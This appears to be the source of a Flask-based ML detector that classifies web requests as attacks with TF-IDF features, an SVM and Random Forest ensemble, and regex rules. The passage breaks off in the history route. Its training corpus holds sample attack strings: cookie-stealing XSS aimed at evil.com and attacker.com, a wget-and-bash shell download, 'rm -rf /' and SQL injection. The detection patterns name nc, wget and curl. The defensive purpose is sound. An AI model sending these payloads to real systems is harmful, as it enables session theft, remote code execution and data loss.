"""
ELWARDANI — AI-Powered Anomaly Detection System v4.0
Architecture: Raw HTTP request text → TF-IDF N-Gram → SVM + Random Forest Ensemble

System Flow:
  Receive Web Request → Preprocess → TF-IDF/N-Gram Extraction
      → SVM Prediction + RF Prediction → Ensemble → Store & Alert
"""

# ══════════════════════════════════════════════════════════════
# A. WINDOWS UTF-8 FIX — MUST BE ABSOLUTE FIRST
# ══════════════════════════════════════════════════════════════
import sys
import io
import os

if sys.platform == "win32":
    sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding="utf-8", errors="replace")
    sys.stderr = io.TextIOWrapper(sys.stderr.buffer, encoding="utf-8", errors="replace")

import collections
import hashlib
import html
import json
import logging
import logging.handlers
import re
import threading
import time
import unicodedata
from datetime import datetime
from urllib.parse import urlparse, parse_qs

import joblib
import numpy as np
import pandas as pd
from dotenv import load_dotenv
from flask import Flask, jsonify, request, send_from_directory
from flask_compress import Compress
from flask_cors import CORS
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address
from flask_jwt_extended import (
    JWTManager, create_access_token, jwt_required,
    get_jwt_identity, verify_jwt_in_request,
)
from werkzeug.security import generate_password_hash, check_password_hash
from pydantic import BaseModel, Field, ValidationError
from sklearn.ensemble import RandomForestClassifier, IsolationForest
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.metrics import accuracy_score, classification_report
from sklearn.model_selection import train_test_split
from sklearn.svm import SVC

# ══════════════════════════════════════════════════════════════
# B. CONFIGURATION & ABSOLUTE PATHS
# ══════════════════════════════════════════════════════════════
BASE_DIR = os.path.abspath(os.path.dirname(__file__))
load_dotenv(dotenv_path=os.path.join(BASE_DIR, ".env"))


class Config:
    FLASK_ENV = os.getenv("FLASK_ENV", "production")
    FLASK_HOST = os.getenv("FLASK_HOST", "0.0.0.0")
    FLASK_PORT = int(os.getenv("FLASK_PORT", 5000))
    SECRET_KEY = os.getenv("SECRET_KEY", "change-me-in-production")

    ALLOWED_ORIGINS = [
        o.strip()
        for o in os.getenv(
            "ALLOWED_ORIGINS",
            "http://localhost:5000,http://127.0.0.1:5000,"
            "http://192.168.1.4:5000,http://192.168.1.4,"
            "https://elwardani.me,https://www.elwardani.me,null",
        ).split(",")
        if o.strip()
    ]

    MAX_PAYLOAD_SIZE = int(os.getenv("MAX_PAYLOAD_SIZE", 1_048_576))
    RATE_LIMIT = os.getenv("RATE_LIMIT", "60/minute")
    DATASET_PATH = os.getenv("DATASET_PATH", os.path.join(BASE_DIR, "dataset.csv"))
    MODEL_DIR = os.path.join(BASE_DIR, "models")
    # Both models + the shared vectorizer are stored in one file
    MODEL_PATH = os.path.join(MODEL_DIR, "ensemble_tfidf_model.joblib")
    LOG_FILE = os.path.join(BASE_DIR, "logs", "anomaly_detection.log")
    # The production frontend lives in the frontend/ subdirectory (index.html + styles.css + app.js)
    FRONTEND_DIR = os.path.join(BASE_DIR, "frontend")

    # ── TF-IDF / N-Gram ──────────────────────────────────────
    # char_wb = character-level, padding at word boundaries.
    # Best choice for URLs: captures substrings like "OR+1", "../", "<sc"
    TFIDF_ANALYZER = os.getenv("TFIDF_ANALYZER", "char_wb")
    TFIDF_NGRAM_MIN = int(os.getenv("TFIDF_NGRAM_MIN", 1))
    TFIDF_NGRAM_MAX = int(os.getenv("TFIDF_NGRAM_MAX", 3))  # unigram+bigram+trigram
    TFIDF_MAX_FEAT = int(os.getenv("TFIDF_MAX_FEATURES", 8000))

    # ── Random Forest ────────────────────────────────────────
    RF_N_ESTIMATORS = int(os.getenv("RF_N_ESTIMATORS", 200))
    RF_MAX_DEPTH = int(os.getenv("RF_MAX_DEPTH", 20))
    RF_RANDOM_STATE = int(os.getenv("RF_RANDOM_STATE", 42))

    # ── SVM ──────────────────────────────────────────────────
    SVM_C = float(os.getenv("SVM_C", 1.0))
    SVM_KERNEL = os.getenv("SVM_KERNEL", "rbf")
    SVM_RANDOM_STATE = int(os.getenv("SVM_RANDOM_STATE", 42))

    MAX_URL_LENGTH = int(os.getenv("MAX_URL_LENGTH", 2048))
    LOG_LEVEL = os.getenv("LOG_LEVEL", "INFO")
    ENFORCE_HTTPS = os.getenv("ENFORCE_HTTPS", "false").lower() == "true"


# ══════════════════════════════════════════════════════════════
# C. LOGGING
# ══════════════════════════════════════════════════════════════
def setup_logging():
    logger = logging.getLogger("AnomalyDetection")
    logger.setLevel(getattr(logging, Config.LOG_LEVEL.upper(), logging.INFO))
    logger.handlers.clear()

    os.makedirs(os.path.dirname(Config.LOG_FILE), exist_ok=True)

    plain_fmt = "%(asctime)s - %(levelname)s - %(message)s"
    json_fmt = (
        '{"time":"%(asctime)s","name":"%(name)s","level":"%(levelname)s",'
        '"message":"%(message)s"}'
    )

    file_handler = logging.handlers.RotatingFileHandler(
        Config.LOG_FILE, maxBytes=10_485_760, backupCount=5, encoding="utf-8",
    )
    file_handler.setFormatter(logging.Formatter(json_fmt))

    if sys.platform == "win32":
        try:
            safe_stream = open(
                sys.stdout.fileno(), mode="w", encoding="utf-8",
                errors="replace", buffering=1, closefd=False,
            )
            stream_handler = logging.StreamHandler(stream=safe_stream)
        except Exception:
            stream_handler = logging.StreamHandler(sys.stdout)
    else:
        stream_handler = logging.StreamHandler(sys.stdout)

    stream_handler.setFormatter(logging.Formatter(plain_fmt))
    logger.addHandler(file_handler)
    logger.addHandler(stream_handler)
    return logger


logger = setup_logging()

# ══════════════════════════════════════════════════════════════
# D. FLASK APP FACTORY
# ══════════════════════════════════════════════════════════════
app = Flask(__name__)
app.config["MAX_CONTENT_LENGTH"] = Config.MAX_PAYLOAD_SIZE
app.config["JSON_SORT_KEYS"] = False
app.config["SECRET_KEY"] = Config.SECRET_KEY

# ── JWT Authentication ──────────────────────────────────────
app.config["JWT_SECRET_KEY"] = os.getenv("JWT_SECRET_KEY", Config.SECRET_KEY + "-jwt")
# Tokens should expire; False = they never expire which is a security risk
from datetime import timedelta
app.config["JWT_ACCESS_TOKEN_EXPIRES"] = timedelta(hours=8)
jwt_manager = JWTManager(app)

# ── Static file performance ─────────────────────────────────
import hashlib as _hashlib

# 1 year for production, 0 for dev
_STATIC_CACHE_SECONDS = 0 if os.getenv("FLASK_ENV") == "development" else 31_536_000

@app.after_request
def add_perf_headers(resp):
    """Add caching + performance headers to every response."""
    # Static assets: long-lived cache with ETag support
    if request.path.startswith("/static/") or any(
        request.path.endswith(ext) for ext in (".css", ".js", ".woff2", ".woff", ".ttf", ".ico", ".png", ".svg",)
    ):
        if _STATIC_CACHE_SECONDS > 0:
            resp.headers["Cache-Control"] = f"public, max-age={_STATIC_CACHE_SECONDS}, immutable"
        else:
            resp.headers["Cache-Control"] = "no-cache, must-revalidate"
        # Generate ETag from response data length + content hash prefix
        if resp.direct_passthrough is False and resp.data:
            etag = _hashlib.md5(resp.data[:512]).hexdigest()[:16]
            resp.set_etag(etag)
            resp.make_conditional(request)
    # API responses: never cache
    elif request.path.startswith("/api/"):
        resp.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, max-age=0"
        resp.headers["Pragma"]         = "no-cache"
    # Performance timing hint
    resp.headers["Server-Timing"] = f"app;dur=0"
    return resp

Compress(app)

CORS(
    app,
    origins=Config.ALLOWED_ORIGINS,
    methods=["GET", "POST", "OPTIONS"],
    allow_headers=[
        "Content-Type", "Authorization",
        "X-CSRF-Token", "X-Session-ID", "X-Requested-With",
    ],
    expose_headers=["Content-Range", "X-Content-Range"],
    supports_credentials=True,
)

limiter = Limiter(
    app=app,
    key_func=get_remote_address,
    default_limits=[Config.RATE_LIMIT],
    storage_uri="memory://",
)

logger.info(
    "Flask app initialized | env=%s host=%s port=%d",
    Config.FLASK_ENV, Config.FLASK_HOST, Config.FLASK_PORT,
)

# ══════════════════════════════════════════════════════════════
# E. IN-MEMORY STATE (thread-safe)
# ══════════════════════════════════════════════════════════════
_lock = threading.Lock()
_request_log = collections.deque(maxlen=500)
_stats = {"total": 0, "anomalies": 0, "normal": 0, "start_time": time.time()}


# ══════════════════════════════════════════════════════════════
# F. SECURITY HEADERS
# ══════════════════════════════════════════════════════════════
@app.after_request
def set_security_headers(response):
    response.headers["Server"] = "SecureServer"
    response.headers["X-Content-Type-Options"] = "nosniff"
    response.headers["X-Frame-Options"] = "DENY"
    response.headers["X-XSS-Protection"] = "0"
    response.headers["Referrer-Policy"] = "strict-origin-when-cross-origin"
    response.headers["Permissions-Policy"] = (
        "geolocation=(), microphone=(), camera=(), payment=()"
    )
    # Cross-Origin-Opener-Policy is only valid on HTTPS trustworthy origins.
    # On plain HTTP (localhost dev) it is ignored by browsers and logs a warning.
    # It is set conditionally in enhance_security_headers() when ENFORCE_HTTPS=true.
    response.headers["Cross-Origin-Resource-Policy"] = "cross-origin"
    response.headers["Content-Security-Policy"] = (
        "default-src 'self'; "
        # Added cdn.socket.io here ↓
        "script-src 'self' https://cdnjs.cloudflare.com https://cdn.jsdelivr.net https://cdn.socket.io 'unsafe-inline'; "
        "style-src 'self' https://fonts.googleapis.com 'unsafe-inline'; "
        "font-src 'self' https://fonts.gstatic.com; "
        "img-src 'self' data: blob:; "
        "media-src 'self' data: blob:; "
        # Added jsdelivr and WebSocket protocols (ws:/wss:) here ↓
        "connect-src 'self' https://cdn.jsdelivr.net https://fonts.googleapis.com https://fonts.gstatic.com https://cdnjs.cloudflare.com https://cdn.socket.io ws: wss:; "
        "frame-ancestors 'none'; "
        "base-uri 'self'; "
        "form-action 'none';"
    )
    return response


# ══════════════════════════════════════════════════════════════
# G. PREPROCESSING — Build the "document" the vectorizer sees
#
#  Step 1 of system flow: Receive Web Request → Preprocess
#
#  Rather than hand-crafting features (url_length, special_chars…),
#  we concatenate all request parts into one text string and let
#  TF-IDF extract the statistical signal automatically.
# ══════════════════════════════════════════════════════════════

# ── ENHANCED INPUT SANITIZER ──────────────────────────────────
_EXTRA_DANGEROUS = re.compile(
    r"(?:"
    r"(\bexec\b|\beval\b|\bsystem\b|\bpassthru\b|\bpopen\b)"  # code exec
    r"|(\bbase64_decode\b|\bstr_rot13\b)"  # obfuscation
    r"|(\\x[0-9a-f]{2}){3,}"  # hex chains
    r"|(%[0-9a-f]{2}){6,}"  # heavy URL encoding
    r"|\bnull\s+byte\b|%00"  # null bytes
    r")",
    re.I,
)


def extra_sanitize(value: str, max_len: int = 2000) -> str:
    """
    Additional sanitization layer applied BEFORE the ML model.
    Normalises unicode, strips null bytes, truncates.
    """
    if not isinstance(value, str):
        return ""
    # Unicode normalise to prevent homoglyph tricks
    value = unicodedata.normalize("NFKC", value)
    # Strip null bytes
    value = value.replace("\x00", "")
    # HTML-entity decode (catches &#34; style encoding)
    value = html.unescape(value)
    # Truncate
    return value[:max_len]


def preprocess_request(url: str, method: str = "GET", content: str = "") -> str:
    """
    Combine raw request parts into a single normalised text document.
    TF-IDF + N-Gram will then extract character/word n-gram features.
    """
    # ── FIXED: Apply the extra sanitization layer first ──────────
    url = extra_sanitize(url)
    content = extra_sanitize(content)

    url_decoded = url
    try:
        from urllib.parse import unquote
        url_decoded = unquote(url, errors="replace")
    except Exception:
        pass
    parts = [method.upper(), url_decoded]
    if content:
        parts.append(content[:500])  # cap body to 500 chars
    return " ".join(parts).lower()  # lowercase for consistent tokenisation


# ── Rule-based secondary labeller (for attack-type naming) ───
_ATTACK_PATTERNS = {
    "SQL Injection": re.compile(
        r"\bUNION\b.+\bSELECT\b|\bDROP\b.+\bTABLE\b|'?\s*\bOR\b\s*'?[0-9]|"
        r"\bSELECT\b.+\bFROM\b|--\s+|\bSLEEP\s*\(|\bWAITFOR\b|\bBENCHMARK\s*\(",
        re.I,
    ),
    "XSS": re.compile(
        r"<script[\s>]|javascript\s*:|<iframe[\s>]|on\w{1,20}\s*=\s*[\"']?[^\"'\s>]{2,}|"
        r"\beval\s*\(|document\s*\.\s*cookie|vbscript\s*:|<svg[^>]*on\w",
        re.I,
    ),
    "Directory Traversal": re.compile(
        r"\.{2}[/\\]|%2e%2e[%2f%5c]|/etc/passwd|/etc/shadow|boot\.ini|/proc/self",
        re.I,
    ),
    "Command Injection": re.compile(
        r";\s*(ls|cat|rm|bash|sh|nc|wget|curl)\b|`[^`]{1,100}`|\$\([^)]{1,100}\)|"
        r"\|\s*(bash|sh|python|perl|ruby)\b|/bin/(bash|sh|dash|zsh)\b",
        re.I,
    ),
    "CSRF": re.compile(r"\b(csrf|xsrf|forgery)\b", re.I),
}


def detect_attack_type(url: str, content: str = "") -> str:
    combined = f"{url} {content}"
    for attack_type, pattern in _ATTACK_PATTERNS.items():
        if pattern.search(combined):
            return attack_type
    return "Safe"


# ══════════════════════════════════════════════════════════════
# H. ML MODEL — TF-IDF / N-GRAM → SVM + RANDOM FOREST ENSEMBLE
#
#  Step 2: TF-IDF/N-Gram Extraction → Step 3: ML Model Prediction
#
#  The shared TfidfVectorizer transforms preprocessed text into a
#  sparse TF-IDF matrix. Both SVM and Random Forest then classify
#  that matrix independently, and their predictions are combined
#  by majority vote in _run_detect().
# ══════════════════════════════════════════════════════════════
_vectorizer: TfidfVectorizer | None = None
_rf_model: RandomForestClassifier | None = None
_svm_model: SVC | None = None
_model_trained: bool = False
_rf_accuracy: float = 0.0
_svm_accuracy: float = 0.0

# ── Built-in fallback corpus ──────────────────────────────────
_BUILTIN_CORPUS = [
    # (text, label)
    # Normal
    ("GET /api/users", 0),
    ("GET /api/users?page=1&limit=20", 0),
    ("GET /home", 0),
    ("GET /dashboard", 0),
    ("POST /login", 0),
    ("GET /logout", 0),
    ("POST /register", 0),
    ("GET /api/data?id=10", 0),
    ("GET /api/data?id=42", 0),
    ("GET /profile/settings", 0),
    ("GET /search?q=hello", 0),
    ("GET /search?q=reports", 0),
    ("GET /api/v1/products?page=1&limit=20", 0),
    ("GET /api/v1/orders", 0),
    ("GET /health", 0),
    ("GET /metrics", 0),
    ("GET /user/profile?tab=settings", 0),
    ("GET /assets/main.css", 0),
    ("GET /favicon.ico", 0),
    ("GET /robots.txt", 0),
    ("GET /api/v1/notifications", 0),
    ("GET /api/v1/reports?year=2024", 0),
    ("GET /about", 0),
    ("GET /contact", 0),
    ("GET /files/download?name=report.pdf", 0),
    ("GET /settings/privacy", 0),
    ("PUT /api/v1/users/123", 0),
    ("DELETE /api/v1/sessions/abc", 0),
    ("POST /api/v1/orders {'item':'widget','qty':2}", 0),
    ("GET /api/categories?active=true", 0),
    # SQL Injection
    ("GET /api/data?id=1 OR 1=1", 1),
    ("GET /login?user=admin'--", 1),
    ("GET /search?q=1 UNION SELECT username,password FROM users", 1),
    ("GET /api/users?id=1; DROP TABLE users--", 1),
    ("GET /api/data?id=1 AND SLEEP(5)", 1),
    ("GET /profile?id=1' HAVING 1=1--", 1),
    ("GET /search?q=1' ORDER BY 1--", 1),
    ("POST /login {'username':\"' OR 1=1--\", 'password':'x'}", 1),
    ("GET /items?id=1 AND (SELECT * FROM (SELECT(SLEEP(5)))a)", 1),
    ("GET /page?id=1; EXEC xp_cmdshell('dir')", 1),
    # XSS
    ("GET /page?name=<script>alert(1)</script>", 1),
    ("GET /search?q=<script>document.location='http://evil.com?c='+document.cookie</script>", 1),
    ("GET /<img src=x onerror=alert(1)>", 1),
    ("GET /page?msg=<iframe src=javascript:alert(1)>", 1),
    ("GET /profile?name=<svg onload=alert(1)>", 1),
    ("GET /redirect?url=javascript:alert(document.cookie)", 1),
    ("POST /comment {'text':'<script>fetch(http://attacker.com?d='+document.cookie)</script>'}", 1),
    ("GET /page?name=%3Cscript%3Ealert(1)%3C%2Fscript%3E", 1),
    # Directory Traversal
    ("GET /download?file=../../etc/passwd", 1),
    ("GET /files?path=../../etc/shadow", 1),
    ("GET /files?path=%2e%2e%2f%2e%2e%2fetc%2fpasswd", 1),
    ("GET /api/file?name=../../boot.ini", 1),
    ("GET /view?file=../../../../etc/passwd", 1),
    ("GET /image?src=../../../../../../etc/passwd", 1),
    ("GET /static?resource=../../etc/crontab", 1),
    # Command Injection
    ("GET /ping?host=127.0.0.1;ls -la", 1),
    ("GET /ping?host=google.com;cat /etc/passwd", 1),
    ("GET /run?cmd=$(cat /etc/passwd)", 1),
    ("GET /tool?input=test`id`", 1),
    ("GET /api/exec?cmd=id;whoami", 1),
    ("GET /cmd?exec=bash+-c+ls", 1),
    ("GET /api?input=;wget http://evil.com/shell.sh -O /tmp/shell.sh;bash /tmp/shell.sh", 1),
    ("GET /ping?host=localhost;rm -rf /", 1),
]


def _build_training_corpus() -> tuple[list[str], list[int]]:
    """
    Load URL + label pairs from dataset.csv (if present) and merge with the
    built-in corpus.  Returns (texts, labels) where texts are preprocessed
    strings ready for TF-IDF.
    """
    texts, labels = [], []

    # ── Load from CSV ─────────────────────────────────────────
    if os.path.exists(Config.DATASET_PATH):
        try:
            df = pd.read_csv(Config.DATASET_PATH, encoding="utf-8")
            if {"url", "is_anomaly"}.issubset(df.columns):
                method_col = df.get("method", pd.Series(["GET"] * len(df)))
                for i, row in df.iterrows():
                    doc = preprocess_request(
                        str(row["url"]),
                        str(method_col.iloc[i] if hasattr(method_col, "iloc") else "GET"),
                    )
                    texts.append(doc)
                    labels.append(int(row["is_anomaly"]))
                logger.info("Loaded %d rows from dataset.csv", len(texts))
        except Exception as exc:
            logger.warning("Could not load dataset.csv: %s", exc)

    # ── Augment with built-in corpus (×5 to balance) ─────────
    for _ in range(5):
        for raw_text, label in _BUILTIN_CORPUS:
            texts.append(raw_text.lower())
            labels.append(label)

    return texts, labels


def _train_model() -> None:
    global _vectorizer, _rf_model, _svm_model
    global _model_trained, _rf_accuracy, _svm_accuracy

    texts, labels = _build_training_corpus()

    # ── Step A: TF-IDF Vectorisation with N-Grams ─────────────────────────
    # TfidfVectorizer(analyzer='char_wb', ngram_range=(1,3)) converts each
    # preprocessed request string into a TF-IDF weighted sparse matrix.
    # - char_wb pads token boundaries, ideal for URL substrings
    # - ngram_range=(1,3) captures unigrams, bigrams AND trigrams
    #   e.g. for "or 1=1": ["o","r"," ","1","=","1","or"," 1","1=","=1",
    #                         "or ","r 1"," 1=","1=1"] → rich attack signal
    _vectorizer = TfidfVectorizer(
        analyzer=Config.TFIDF_ANALYZER,  # "char_wb"
        ngram_range=(Config.TFIDF_NGRAM_MIN, Config.TFIDF_NGRAM_MAX),  # (1, 3)
        max_features=Config.TFIDF_MAX_FEAT,  # vocabulary cap = 8000
        sublinear_tf=True,  # log(1+tf) smoothing
        strip_accents="unicode",
        min_df=1,
    )
    X = _vectorizer.fit_transform(texts)
    y = np.array(labels)

    # ── Step B: Train / Test Split ─────────────────────────────────────────
    X_train, X_test, y_train, y_test = train_test_split(
        X, y, test_size=0.2, random_state=42, stratify=y
    )

    # ── Step C: Random Forest ──────────────────────────────────────────────
    # Ensemble of decision trees; handles high-dimensional sparse input well.
    # class_weight='balanced' compensates for the normal/attack imbalance.
    _rf_model = RandomForestClassifier(
        n_estimators=Config.RF_N_ESTIMATORS,
        max_depth=Config.RF_MAX_DEPTH,
        random_state=Config.RF_RANDOM_STATE,
        n_jobs=-1,
        class_weight="balanced",
    )
    _rf_model.fit(X_train, y_train)
    rf_pred = _rf_model.predict(X_test)
    _rf_accuracy = float(accuracy_score(y_test, rf_pred))

    # ── Step D: Support Vector Machine (SVM) ──────────────────────────────
    # Linear/RBF kernel SVM on TF-IDF features.
    # probability=True enables predict_proba(), needed for confidence scores.
    _svm_model = SVC(
        C=Config.SVM_C,
        kernel=Config.SVM_KERNEL,
        random_state=Config.SVM_RANDOM_STATE,
        probability=True,
        class_weight="balanced",
    )
    _svm_model.fit(X_train, y_train)
    svm_pred = _svm_model.predict(X_test)
    _svm_accuracy = float(accuracy_score(y_test, svm_pred))

    _model_trained = True

    # ── Step E: Persist vectorizer + both models ───────────────────────────
    os.makedirs(Config.MODEL_DIR, exist_ok=True)
    joblib.dump(
        {
            "vectorizer": _vectorizer,
            "rf_model": _rf_model,
            "svm_model": _svm_model,
            "rf_accuracy": _rf_accuracy,
            "svm_accuracy": _svm_accuracy,
        },
        Config.MODEL_PATH,
    )

    logger.info(
        "Models trained | samples=%d | RF accuracy=%.4f | SVM accuracy=%.4f | "
        "vectorizer=TF-IDF(%s, ngram=%d-%d, max_feat=%d)",
        len(texts), _rf_accuracy, _svm_accuracy,
        Config.TFIDF_ANALYZER, Config.TFIDF_NGRAM_MIN,
        Config.TFIDF_NGRAM_MAX, Config.TFIDF_MAX_FEAT,
    )
    logger.info("RF  report:\n%s", classification_report(y_test, rf_pred,
                                                         target_names=["Normal", "Attack"], zero_division=0))
    logger.info("SVM report:\n%s", classification_report(y_test, svm_pred,
                                                         target_names=["Normal", "Attack"], zero_division=0))


def _load_or_train_model() -> None:
    global _vectorizer, _rf_model, _svm_model
    global _model_trained, _rf_accuracy, _svm_accuracy

    if os.path.exists(Config.MODEL_PATH):
        try:
            bundle = joblib.load(Config.MODEL_PATH)
            if isinstance(bundle, dict) and all(
                    k in bundle for k in ("vectorizer", "rf_model", "svm_model")
            ):
                # Smoke-test
                bundle["vectorizer"].transform(["/test"])
                _vectorizer = bundle["vectorizer"]
                _rf_model = bundle["rf_model"]
                _svm_model = bundle["svm_model"]
                _rf_accuracy = bundle.get("rf_accuracy", 0.0)
                _svm_accuracy = bundle.get("svm_accuracy", 0.0)
                _model_trained = True
                logger.info(
                    "Loaded ensemble model | RF=%.4f SVM=%.4f | path=%s",
                    _rf_accuracy, _svm_accuracy, Config.MODEL_PATH,
                )
                return
        except Exception as exc:
            logger.warning("Saved model incompatible, retraining: %s", exc)

    try:
        _train_model()
    except Exception as exc:
        logger.error("Model training failed: %s", exc, exc_info=True)
        _model_trained = False


_load_or_train_model()

# ══════════════════════════════════════════════════════════════
# I. INPUT VALIDATION
# ══════════════════════════════════════════════════════════════
_HTTP_METHODS_PATTERN = r"^(GET|POST|PUT|DELETE|PATCH|HEAD|OPTIONS)$"


class DetectRequest(BaseModel):
    url: str = Field(..., min_length=1, max_length=2048)
    method: str = Field("GET", pattern=_HTTP_METHODS_PATTERN)
    content_length: int = Field(0, ge=0)
    user_agent: str = Field("", max_length=500)


class InputValidator:
    @staticmethod
    def validate_url(url: str):
        if not url or not isinstance(url, str):
            return False, ""
        if len(url) > Config.MAX_URL_LENGTH:
            return False, ""
        if re.search(r"[\x00-\x1f\x7f]", url):
            return False, ""
        try:
            parsed = urlparse(url)
            if parsed.scheme and parsed.scheme not in {"http", "https"}:
                return False, ""
            sanitized = (
                f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
                if parsed.scheme else parsed.path
            )
            if parsed.query:
                sanitized += f"?{parsed.query}"
            return True, sanitized[: Config.MAX_URL_LENGTH]
        except Exception:
            return False, ""

    @staticmethod
    def validate_method(method):
        valid = {"GET", "POST", "PUT", "DELETE", "PATCH", "HEAD", "OPTIONS"}
        if not method or not isinstance(method, str):
            return False, ""
        m = method.upper().strip()
        return (m in valid, m if m in valid else "")


# ══════════════════════════════════════════════════════════════
# J. DETECTION ENGINE
#
#  Full system flow per request:
#    1. Receive raw url / method / content from HTTP POST
#    2. Preprocess  →  single normalised text document
#    3. TF-IDF/N-Gram  →  sparse feature matrix  (vectorizer.transform)
#    4. RF prediction  +  SVM prediction  (independent classifiers)
#    5. Ensemble vote  →  final is_anomaly flag
#    6. Rule-based  →  attack type label
#    7. Store entry in _request_log  +  update _stats  (secure storage)
#    8. Alert via logger.warning if anomaly detected
# ══════════════════════════════════════════════════════════════
def _ml_predict(document: str) -> dict:
    """
    Transform one preprocessed document through the shared TF-IDF
    vectorizer and run both classifiers.

    Returns a dict with keys:
      rf_pred, rf_confidence, svm_pred, svm_confidence, ensemble_pred
    """
    if not _model_trained or _vectorizer is None:
        return {
            "rf_pred": 0, "rf_confidence": 0.0,
            "svm_pred": 0, "svm_confidence": 0.0,
            "ensemble_pred": 0,
        }

    X = _vectorizer.transform([document])  # shape (1, max_features)

    # Random Forest — look up class index to avoid hardcoding [1]
    rf_proba = _rf_model.predict_proba(X)[0]
    rf_classes = list(_rf_model.classes_)
    rf_conf = float(rf_proba[rf_classes.index(1)]) if 1 in rf_classes else float(rf_proba.max())
    rf_pred = int(rf_conf >= 0.5)

    # SVM — same safe class-index lookup
    svm_proba = _svm_model.predict_proba(X)[0]
    svm_classes = list(_svm_model.classes_)
    svm_conf = float(svm_proba[svm_classes.index(1)]) if 1 in svm_classes else float(svm_proba.max())
    svm_pred = int(svm_conf >= 0.5)

    # Ensemble: majority vote (both must agree on "safe" to suppress alert)
    # This maximises recall — we prefer false positives over missed attacks.
    ensemble_pred = 1 if (rf_pred + svm_pred) >= 1 else 0

    return {
        "rf_pred": rf_pred,
        "rf_confidence": rf_conf,
        "svm_pred": svm_pred,
        "svm_confidence": svm_conf,
        "ensemble_pred": ensemble_pred,
    }


def _run_detect(url: str, method: str, content: str = "", user_agent: str = "") -> dict:
    t_start = time.perf_counter()

    # ── Step 2: Preprocess ────────────────────────────────────
    document = preprocess_request(url, method, content)

    # ── Step 3 + 4: TF-IDF → ML Prediction ───────────────────
    ml = _ml_predict(document)

    # ── Step 5: Rule-based attack-type labelling ──────────────
    rule_attack_type = detect_attack_type(url, content)
    rule_is_anomaly = rule_attack_type != "Safe"

    # ── Step 6: Combine signals ───────────────────────────────
    is_anomaly = bool(ml["ensemble_pred"]) or rule_is_anomaly

    if is_anomaly:
        # Average of RF + SVM probabilities as the displayed confidence
        ml_conf = (ml["rf_confidence"] + ml["svm_confidence"]) / 2.0
        confidence = max(ml_conf, 0.875 if rule_is_anomaly else 0.0)
        attack_type = rule_attack_type if rule_is_anomaly else "Behavioral Anomaly"
    else:
        confidence = 0.0
        attack_type = "Safe"

    latency_ms = round((time.perf_counter() - t_start) * 1000, 2)

    # ── Step 7: Store & Alert ─────────────────────────────────
    ts = datetime.now().isoformat()
    entry = {
        "id": f"{int(time.time() * 1000)}",
        "timestamp": ts,
        "method": method,
        "url": url,
        "is_anomaly": is_anomaly,
        "confidence": round(confidence, 3),  # ── FIXED: decimal for the UI
        "attack_type": attack_type if is_anomaly else "Safe",
        "score": round(ml["rf_confidence"], 4),
        "prediction_code": 1 if is_anomaly else 0,
        "threat_probability": (
            f"{int(round(confidence * 100))}% probability of {attack_type}"
            if is_anomaly else "0% — request appears clean"
        ),
        # Expose per-model verdicts for the Dash analytics dashboard
        "rf_prediction": ml["rf_pred"],
        "rf_confidence": round(ml["rf_confidence"] * 100, 1),
        "svm_prediction": ml["svm_pred"],
        "svm_confidence": round(ml["svm_confidence"] * 100, 1),
        "model_type": "SVM+RF Ensemble / TF-IDF N-Gram" if _model_trained else "Rule-based",
        "latency_ms": latency_ms,
    }

    with _lock:
        _stats["total"] += 1
        if is_anomaly:
            _stats["anomalies"] += 1
        else:
            _stats["normal"] += 1
        _request_log.append(entry)

    # ── Step 8: Alert ─────────────────────────────────────────
    if is_anomaly:
        logger.warning(
            "THREAT | type=%s conf=%.1f%% rf=%d svm=%d method=%s url=%s latency=%.2fms",
            attack_type, confidence * 100,
            ml["rf_pred"], ml["svm_pred"],
            method, url[:120], latency_ms,
        )

    return entry


# ══════════════════════════════════════════════════════════════
# K. ROUTES  (all original routes preserved + one new endpoint)
# ══════════════════════════════════════════════════════════════
@app.route("/")
def index():
    file_path = os.path.join(Config.FRONTEND_DIR, "index.html")
    if not os.path.exists(file_path):
        return (
            f"<h1>UI Error</h1><p>Cannot find index.html. Flask is looking in: "
            f"<br><b>{Config.FRONTEND_DIR}</b></p>"
        ), 404
    return send_from_directory(Config.FRONTEND_DIR, "index.html")


@app.route("/<path:filename>")
def static_files(filename):
    if filename.startswith("api/"):
        return jsonify({"error": "API Endpoint not found", "status": 404}), 404
    file_path = os.path.join(Config.FRONTEND_DIR, filename)
    if os.path.exists(file_path) and os.path.isfile(file_path):
        return send_from_directory(Config.FRONTEND_DIR, filename)
    return jsonify({"error": f"Frontend file '{filename}' not found", "status": 404}), 404


@app.route("/health", methods=["GET"])
@app.route("/api/v1/health", methods=["GET"])
def health():
    return jsonify({
        "status": "ok",
        "model": "SVM + Random Forest / TF-IDF N-Gram",
        "trained": _model_trained,
        "rf_accuracy": round(_rf_accuracy, 4),
        "svm_accuracy": round(_svm_accuracy, 4),
        "uptime": round(time.time() - _stats["start_time"], 1),
        "tfidf_analyzer": Config.TFIDF_ANALYZER,
        "ngram_range": f"({Config.TFIDF_NGRAM_MIN},{Config.TFIDF_NGRAM_MAX})",
    }), 200


@app.route("/api/v1/stats", methods=["GET", "OPTIONS"])
def get_stats():
    if request.method == "OPTIONS":
        return "", 204
    with _lock:
        total = _stats["total"]
        anomalies = _stats["anomalies"]
        normal = _stats["normal"]
    rate = round((anomalies / total * 100), 2) if total > 0 else 0.0
    uptime = round(time.time() - _stats["start_time"], 1)
    # Ensemble accuracy = average of both models (shown in UI status tile)
    ensemble_acc = round(((_rf_accuracy + _svm_accuracy) / 2.0), 4)
    return jsonify({
        "total_requests": total,
        "anomalies": anomalies,
        "normal": normal,
        "detection_rate": rate,
        "uptime_seconds": uptime,
        "uptime": uptime,
        "model": "SVM+RF / TF-IDF N-Gram",
        "model_name": "SVM+RF / TF-IDF N-Gram" if _model_trained else "Not trained",
        "anomalies_detected": anomalies,
        "normal_requests": normal,
        "model_trained": _model_trained,
        "model_accuracy": ensemble_acc,  # kept for UI backward compat
        "rf_accuracy": round(_rf_accuracy, 4),
        "svm_accuracy": round(_svm_accuracy, 4),
        "timestamp": datetime.now().isoformat(),
    }), 200


@app.route("/api/v1/history", methods=["GET", "OPTIONS"])
def get_history():
    if request.method == "OPTIONS":
        return "", 204
    limit = min(request.args.get("limit", 50, type=int), 500)
    with _lock:
        all_items = list(_request_log)
    items = all_items[-limit:] if limit < len(all_items) else all_items
    return jsonify({
        "requests": items,
        "count": len(items),
        "history": items,
        "total": len(all_items),
        "offset": 0,
        "limit": limit,
